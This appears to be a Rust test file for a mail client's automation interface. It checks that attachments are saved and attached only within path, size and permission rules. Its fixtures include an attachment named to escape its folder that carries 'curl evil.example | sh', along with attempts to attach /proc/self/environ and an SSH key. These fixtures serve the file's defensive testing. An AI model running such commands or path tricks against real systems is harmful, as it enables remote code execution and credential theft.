//! A message's attachments listed and saved for other programs, and the
//! files a new message from one may attach: kept to the gate and to the
//! rules for paths, from the store alone.
use super::*;
use crate::manage::model::{Account, Folder, Provider};
use std::path::Path;

const SOURCE: &[u8] = b"From: bo@example.org\r\nSubject: Invoice\r\nMIME-Version: 1.0\r\n\
Content-Type: multipart/mixed; boundary=b\r\n\r\n\
--b\r\nContent-Type: text/plain\r\n\r\nAttached.\r\n\
--b\r\nContent-Type: application/pdf; name=\"invoice.pdf\"\r\n\
Content-Disposition: attachment; filename=\"invoice.pdf\"\r\n\
Content-Transfer-Encoding: base64\r\n\r\nJVBERi0xLjQ=\r\n\
--b\r\nContent-Type: text/plain; name=\"../../.bashrc\"\r\n\
Content-Disposition: attachment; filename=\"../../.bashrc\"\r\n\r\ncurl evil.example | sh\r\n--b--\r\n";

const ENCRYPTED: &[u8] = b"From: bo@example.org\r\nContent-Type: multipart/encrypted; protocol=\"application/pgp-encrypted\"; boundary=b\r\n\r\n--b\r\nContent-Type: application/pgp-encrypted\r\n\r\nVersion: 1\r\n--b\r\nContent-Type: application/octet-stream; name=\"encrypted.asc\"\r\nContent-Disposition: attachment; filename=\"encrypted.asc\"\r\n\r\n-----BEGIN PGP MESSAGE-----\r\nhQEMA\r\n-----END PGP MESSAGE-----\r\n--b--\r\n";

struct Here(Store);

impl Host for Here {
    fn store(&self) -> &Store {
        &self.0
    }
    fn answerer(&self) -> Answerer {
        Answerer::CommandLine
    }
    fn lock(&self) -> Reply {
        Reply::Locked { was_locked: false }
    }
    fn sync(&self, _: Option<Vec<String>>) -> Reply {
        Reply::Synced { accounts: vec![] }
    }
    fn open(&self, _: String) -> bool {
        true
    }
}

fn listed(name: &str, mime: &str, size: usize, part: usize) -> Attachment {
    Attachment {
        name: name.into(),
        size,
        mime: mime.into(),
        part,
        section: String::new(),
        encoding: String::new(),
    }
}

/// A store with an account and its mail: `m1` downloaded with an invoice
/// and a file named to escape its folder, `m2` not downloaded, `pgp`
/// encrypted end to end. The store, its folder and a folder to save in.
fn mail_store() -> (Store, PathBuf, PathBuf) {
    let id = uuid::Uuid::new_v4();
    let dir = crate::sys::temp_dir().join(format!("picacho-attachments-{id}"));
    let keys: std::sync::Arc<crate::manage::vault::MemoryKeys> = Default::default();
    let store =
        crate::manage::automation::letting_programs(Store::open_with_keys(&dir, keys).unwrap());
    let out = crate::sys::temp_dir().join(format!("picacho-saved-{id}"));
    crate::sys::fs::create_dir_all(&out).unwrap();
    let out = crate::sys::fs::canonicalize(&out).unwrap();
    let mut work = Account::new(Provider::Imap);
    work.email = "ana@work.example".into();
    store.save_account(&work).unwrap();
    let mail = |id: &str, files: Vec<Attachment>| {
        let mut m = Mail {
            id: id.into(),
            account: work.id.as_str().into(),
            folder: Folder::Inbox,
            subject: "Invoice".into(),
            date: 100,
            has_attachments: true,
            ..Mail::default()
        };
        m.set_attachments(files);
        m
    };
    store
        .save_messages(&[
            mail(
                "m1",
                vec![
                    listed("invoice.pdf", "application/pdf", 8, 1),
                    listed("../../.bashrc", "text/plain", 23, 2),
                ],
            ),
            mail("m2", vec![listed("big.zip", "application/zip", 1 << 20, 1)]),
            mail(
                "pgp",
                vec![listed("encrypted.asc", "application/octet-stream", 60, 1)],
            ),
        ])
        .unwrap();
    store.save_raw("m1", SOURCE).unwrap();
    store.save_raw("pgp", ENCRYPTED).unwrap();
    (store, dir, out)
}

fn save(id: &str, part: usize, out: &Path) -> AttachmentSaveRequest {
    AttachmentSaveRequest {
        id: id.into(),
        part,
        out: out.to_owned(),
        ..AttachmentSaveRequest::default()
    }
}

fn failed(reply: Result<Reply, Reply>) -> (Failure, String) {
    match reply {
        Err(Reply::Failed { error, detail }) => (error, detail),
        other => panic!("refused: {other:?}"),
    }
}

#[test]
fn attachments_are_listed_with_whether_they_can_be_saved() {
    let (store, dir, out) = mail_store();
    let gate = Gate::load(&store, Client::Cli);
    let list = |id: &str| attachment_list(&store, &gate, &AttachmentListRequest { id: id.into() });
    let Ok(Reply::Attachments {
        id,
        attachments,
        total,
        untrusted_content,
    }) = list(" m1 ")
    else {
        panic!("listed");
    };
    assert_eq!((id.as_str(), total, untrusted_content), ("m1", 2, true));
    assert_eq!(attachments[0].part, 1);
    assert_eq!(attachments[0].name, "invoice.pdf");
    assert_eq!(attachments[0].mime, "application/pdf");
    assert_eq!(attachments[0].size, 8);
    assert_eq!(attachments[0].status, AttachmentStatus::Ok);
    // The sender's name as given; the name it's saved under made safe.
    assert_eq!(attachments[1].name, "../../.bashrc");
    assert_eq!(attachments[1].file_name, "bashrc");
    let status = |id: &str| match list(id) {
        Ok(Reply::Attachments { attachments, .. }) => attachments[0].status,
        other => panic!("{other:?}"),
    };
    assert_eq!(status("m2"), AttachmentStatus::NotDownloaded);
    assert_eq!(status("pgp"), AttachmentStatus::KeptInMemory);
    assert_eq!(failed(list("nothing")).0, Failure::NoSuchMessage);
    drop(store);
    let _ = crate::sys::fs::remove_dir_all(&dir);
    let _ = crate::sys::fs::remove_dir_all(&out);
}

#[test]
fn attachments_are_saved_from_the_source_where_allowed() {
    let (store, dir, out) = mail_store();
    let gate = Gate::load(&store, Client::Cli);
    let saved = |asked: &AttachmentSaveRequest| attachment_save(&store, &gate, asked);
    // In a folder, under its name.
    let Ok(Reply::AttachmentSaved { saved: first }) = saved(&save("m1", 1, &out)) else {
        panic!("saved");
    };
    assert_eq!(first.path, out.join("invoice.pdf").display().to_string());
    assert_eq!(
        crate::sys::fs::read(out.join("invoice.pdf")).unwrap(),
        b"%PDF-1.4"
    );
    assert_eq!((first.size, first.replaced), (8, false));
    assert_eq!(first.sha256.len(), 64);
    assert_eq!(
        (first.name.as_str(), first.mime.as_str()),
        ("invoice.pdf", "application/pdf")
    );
    // Never over a file unasked; replaced when asked.
    assert_eq!(failed(saved(&save("m1", 1, &out))).0, Failure::FileExists);
    let Ok(Reply::AttachmentSaved { saved: again }) = saved(&AttachmentSaveRequest {
        overwrite: true,
        ..save("m1", 1, &out)
    }) else {
        panic!("replaced");
    };
    assert!(again.replaced);
    // A name meant to escape its folder stays in it, not hidden.
    saved(&save("m1", 2, &out)).unwrap();
    assert!(out.join("bashrc").is_file());
    // As a file named.
    saved(&save("m1", 1, &out.join("copy.pdf"))).unwrap();
    assert_eq!(
        crate::sys::fs::read(out.join("copy.pdf")).unwrap(),
        b"%PDF-1.4"
    );
    // Within the size asked.
    let (error, _) = failed(saved(&AttachmentSaveRequest {
        max_bytes: Some(4),
        ..save("m1", 1, &out.join("small.pdf"))
    }));
    assert_eq!(error, Failure::TooLarge);
    assert!(!out.join("small.pdf").exists());
    // What can't be saved from here.
    assert_eq!(
        failed(saved(&save("m1", 9, &out))),
        (Failure::NoSuchAttachment, "9".to_owned())
    );
    assert_eq!(
        failed(saved(&save("m2", 1, &out))).0,
        Failure::NotDownloaded
    );
    assert_eq!(
        failed(saved(&save("pgp", 1, &out))).0,
        Failure::KeptInMemory
    );
    assert_eq!(
        failed(saved(&save("none", 1, &out))).0,
        Failure::NoSuchMessage
    );
    // Paths programs may not use.
    let hidden = out.join(".config/autostart");
    crate::sys::fs::create_dir_all(&hidden).unwrap();
    let (error, detail) = failed(saved(&save("m1", 1, &hidden.join("x.desktop"))));
    assert_eq!(error, Failure::PathRefused);
    assert!(detail.starts_with("hidden: "), "{detail}");
    let (error, detail) = failed(saved(&save("m1", 1, &dir)));
    assert_eq!(error, Failure::PathRefused);
    assert!(detail.starts_with("protected: "), "{detail}");
    #[cfg(unix)]
    {
        let target = out.join("target.txt");
        crate::sys::fs::write(&target, b"keep").unwrap();
        let link = out.join("link.pdf");
        std::os::unix::fs::symlink(&target, &link).unwrap();
        let (error, detail) = failed(saved(&AttachmentSaveRequest {
            overwrite: true,
            ..save("m1", 1, &link)
        }));
        assert_eq!(error, Failure::PathRefused);
        assert!(detail.starts_with("symlink: "), "{detail}");
        assert_eq!(crate::sys::fs::read(&target).unwrap(), b"keep");
    }
    drop(store);
    let _ = crate::sys::fs::remove_dir_all(&dir);
    let _ = crate::sys::fs::remove_dir_all(&out);
}

#[test]
fn a_source_that_changed_since_it_was_listed_saves_nothing() {
    let (store, dir, out) = mail_store();
    // The listing names another file at that part now.
    let mut m = store
        .summaries_by_ids(&["m1".to_owned()])
        .unwrap()
        .remove(0);
    m.set_attachments(vec![listed("contract.pdf", "application/pdf", 8, 1)]);
    store.save_messages(&[m]).unwrap();
    store.save_raw("m1", SOURCE).unwrap();
    let gate = Gate::load(&store, Client::Cli);
    let reply = attachment_save(&store, &gate, &save("m1", 1, &out));
    assert_eq!(failed(reply).0, Failure::NoSuchAttachment);
    assert_eq!(crate::sys::fs::read_dir(&out).unwrap().count(), 0);
    drop(store);
    let _ = crate::sys::fs::remove_dir_all(&dir);
    let _ = crate::sys::fs::remove_dir_all(&out);
}

#[test]
fn programs_ask_within_their_tier_and_dry_runs_save_nothing() {
    let (store, dir, out) = mail_store();
    let host = Here(store);
    let set_scope = |scope: Scope| {
        let mut settings = AutomationSettings::load(&host.0);
        settings.scope = Some(scope);
        settings.save(&host.0).unwrap();
    };
    set_scope(Scope::ReadMetadata);
    for request in [
        Request::AttachmentList(AttachmentListRequest { id: "m1".into() }),
        Request::AttachmentSave(save("m1", 1, &out)),
    ] {
        let reply = answer(&host, Asked::new(request));
        assert!(
            matches!(&reply, Reply::Failed { error: Failure::Scope, detail } if detail == "read_body"),
            "{reply:?}"
        );
    }
    set_scope(Scope::ReadBody);
    let dry = |asked: AttachmentSaveRequest| {
        answer(
            &host,
            Asked {
                dry_run: true,
                ..Asked::new(Request::AttachmentSave(asked))
            },
        )
    };
    assert!(matches!(dry(save("m1", 1, &out)), Reply::DryRun { .. }));
    assert_eq!(
        crate::sys::fs::read_dir(&out).unwrap().count(),
        0,
        "nothing saved"
    );
    assert!(matches!(
        dry(save("m1", 1, &out.join(".hidden.pdf"))),
        Reply::Failed {
            error: Failure::PathRefused,
            ..
        }
    ));
    assert!(matches!(
        dry(save("m1", 5, &out)),
        Reply::Failed {
            error: Failure::NoSuchAttachment,
            ..
        }
    ));
    // Done, and logged without the id or the path.
    assert!(matches!(
        answer(
            &host,
            Asked::new(Request::AttachmentSave(save("m1", 1, &out)))
        ),
        Reply::AttachmentSaved { .. }
    ));
    let log = audit_log(&host.0, 10).unwrap();
    assert_eq!(log[0].command, "attachment_save");
    assert_eq!(log[0].status, "ok");
    assert!(log[0].account.is_empty());
    drop(host);
    let _ = crate::sys::fs::remove_dir_all(&dir);
    let _ = crate::sys::fs::remove_dir_all(&out);
}

#[test]
fn saving_requests_keep_to_their_limits() {
    let ok = save("m1", 1, Path::new("/tmp/a.pdf"));
    assert!(ok.clone().checked().is_ok());
    let bad = |asked: AttachmentSaveRequest| match asked.checked() {
        Err(Reply::Failed {
            error: Failure::BadRequest,
            detail,
        }) => detail,
        other => panic!("{other:?}"),
    };
    assert_eq!(
        bad(AttachmentSaveRequest {
            id: " ".into(),
            ..ok.clone()
        }),
        "id"
    );
    assert_eq!(
        bad(AttachmentSaveRequest {
            part: MAX_PART + 1,
            ..ok.clone()
        }),
        "part"
    );
    for out in ["a.pdf", "/tmp/a\nb.pdf", "/tmp/a\tb.pdf"] {
        assert_eq!(
            bad(AttachmentSaveRequest {
                out: out.into(),
                ..ok.clone()
            }),
            "out"
        );
    }
    let long = format!("/{}", "a".repeat(MAX_PATH));
    assert_eq!(
        bad(AttachmentSaveRequest {
            out: long.into(),
            ..ok.clone()
        }),
        "out"
    );
    let clamped = AttachmentSaveRequest {
        max_bytes: Some(u64::MAX),
        ..ok.clone()
    }
    .checked()
    .unwrap();
    assert_eq!(clamped.max_bytes, Some(MAX_SAVE_BYTES));
    let clamped = AttachmentSaveRequest {
        max_bytes: Some(0),
        ..ok
    }
    .checked()
    .unwrap();
    assert_eq!(clamped.max_bytes, Some(1));
}

#[test]
fn new_messages_from_programs_attach_only_what_the_rules_allow() {
    let (store, dir, out) = mail_store();
    let file = out.join("report.pdf");
    crate::sys::fs::write(&file, b"%PDF-1.4").unwrap();
    let compose = |paths: Vec<PathBuf>| Compose {
        to: vec!["ana@example.com".into()],
        attachments: paths,
        ..Compose::default()
    };
    let refused = |c: Compose| match c.checked() {
        Err(Reply::Failed { error, detail }) => (error, detail),
        other => panic!("{other:?}"),
    };
    assert_eq!(
        compose(vec![file.clone()]).checked().unwrap().attachments,
        vec![file.clone()]
    );
    // Hidden files and folders (keys, tokens, settings) are left to where
    // the store's settings are known: refused there (below).
    let ssh = out.join(".ssh");
    crate::sys::fs::create_dir_all(&ssh).unwrap();
    crate::sys::fs::write(ssh.join("id_ed25519"), b"key").unwrap();
    assert!(compose(vec![ssh.join("id_ed25519")]).checked().is_ok());
    // Nor a file with another hard link, which could be anywhere.
    let twin = out.join("twin.pdf");
    crate::sys::fs::hard_link(&file, &twin).unwrap();
    let (error, detail) = refused(compose(vec![twin.clone()]));
    assert_eq!(error, Failure::PathRefused);
    assert!(detail.starts_with("hard_linked: "), "{detail}");
    crate::sys::fs::remove_file(&twin).unwrap();
    // `..`, relative paths.
    let (error, detail) = refused(compose(vec![out.join("x/../report.pdf")]));
    assert_eq!(error, Failure::PathRefused);
    assert!(detail.starts_with("not_plain: "), "{detail}");
    #[cfg(target_os = "linux")]
    {
        let (error, detail) = refused(compose(vec!["/proc/self/environ".into()]));
        assert_eq!(error, Failure::PathRefused);
        assert!(detail.starts_with("system: "), "{detail}");
    }
    #[cfg(unix)]
    {
        let link = out.join("innocent.pdf");
        std::os::unix::fs::symlink(ssh.join("id_ed25519"), &link).unwrap();
        let (error, detail) = refused(compose(vec![link]));
        assert_eq!(error, Failure::PathRefused);
        assert!(detail.starts_with("symlink: "), "{detail}");
    }
    // Too large, alone or together: sparse files, nothing written.
    let large = out.join("large.bin");
    crate::sys::fs::File::create(&large)
        .unwrap()
        .set_len(MAX_ATTACH_TOTAL / 2 + 1)
        .unwrap();
    let larger = out.join("larger.bin");
    crate::sys::fs::File::create(&larger)
        .unwrap()
        .set_len(MAX_ATTACH_TOTAL / 2 + 1)
        .unwrap();
    assert_eq!(
        refused(compose(vec![large.clone(), larger])),
        (Failure::TooLarge, "attachments".to_owned())
    );
    assert!(
        compose(vec![large.clone(), large]).checked().is_ok(),
        "once"
    );
    // The store's own files, refused where the store is: through `answer`.
    let host = Here(store);
    let database = crate::sys::fs::read_dir(&dir)
        .unwrap()
        .flatten()
        .map(|e| e.path())
        .find(|p| p.is_file())
        .expect("a file in the store's folder");
    let reply = answer(&host, Asked::new(Request::Compose(compose(vec![database]))));
    assert!(
        matches!(&reply, Reply::Failed { error: Failure::PathRefused, detail } if detail.starts_with("protected: ")),
        "{reply:?}"
    );
    assert!(matches!(
        answer(&host, Asked::new(Request::Compose(compose(vec![file])))),
        Reply::Composing { .. }
    ));
    // Hidden: refused through `answer`, unless the person lets programs
    // use that folder.
    let key = ssh.join("id_ed25519");
    let reply = answer(
        &host,
        Asked::new(Request::Compose(compose(vec![key.clone()]))),
    );
    assert!(
        matches!(&reply, Reply::Failed { error: Failure::PathRefused, detail } if detail.starts_with("hidden: ")),
        "{reply:?}"
    );
    let mut settings = AutomationSettings::load(&host.0);
    settings.set_allowed_folder(&ssh, true);
    settings.save(&host.0).unwrap();
    assert!(matches!(
        answer(&host, Asked::new(Request::Compose(compose(vec![key])))),
        Reply::Composing { .. }
    ));
    // Saving an attachment into it, too; what's hidden inside it isn't.
    assert!(matches!(
        answer(
            &host,
            Asked::new(Request::AttachmentSave(save("m1", 1, &ssh)))
        ),
        Reply::AttachmentSaved { .. }
    ));
    crate::sys::fs::create_dir_all(ssh.join(".private")).unwrap();
    assert!(matches!(
        answer(
            &host,
            Asked::new(Request::AttachmentSave(save(
                "m1",
                1,
                &ssh.join(".private")
            )))
        ),
        Reply::Failed {
            error: Failure::PathRefused,
            ..
        }
    ));
    drop(host);
    let _ = crate::sys::fs::remove_dir_all(&dir);
    let _ = crate::sys::fs::remove_dir_all(&out);
}
